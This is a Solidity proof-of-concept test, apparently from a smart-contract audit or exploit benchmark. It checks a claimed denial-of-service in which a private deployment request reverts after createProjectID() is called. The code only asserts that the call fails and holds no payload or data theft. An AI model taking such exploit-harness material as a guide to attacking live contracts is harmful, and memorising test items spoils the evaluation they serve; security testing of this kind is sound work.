// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_110_L02_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _runPrivateDeploymentPath();
    }

    function _runPrivateDeploymentPath() private {
        address user = address(0xB0B);

        vm.prank(user);
        bytes32 pid = blueprint.createProjectID();

        bytes memory data = abi.encodeWithSignature(
            "createProjectIDAndPrivateDeploymentRequest(bytes32,string,address,string)",
            pid,
            "base64Proposal",
            workerAddress,
            "https://server.example"
        );

        vm.prank(user);
        (bool ok,) = address(blueprint).call(data);

        // The claimed DoS: after createProjectID(), the private deployment
        // request path also reverts because it routes through setProjectId().
        assertFalse(ok, "private deployment request succeeded; claim breadth falsified");
    }
}
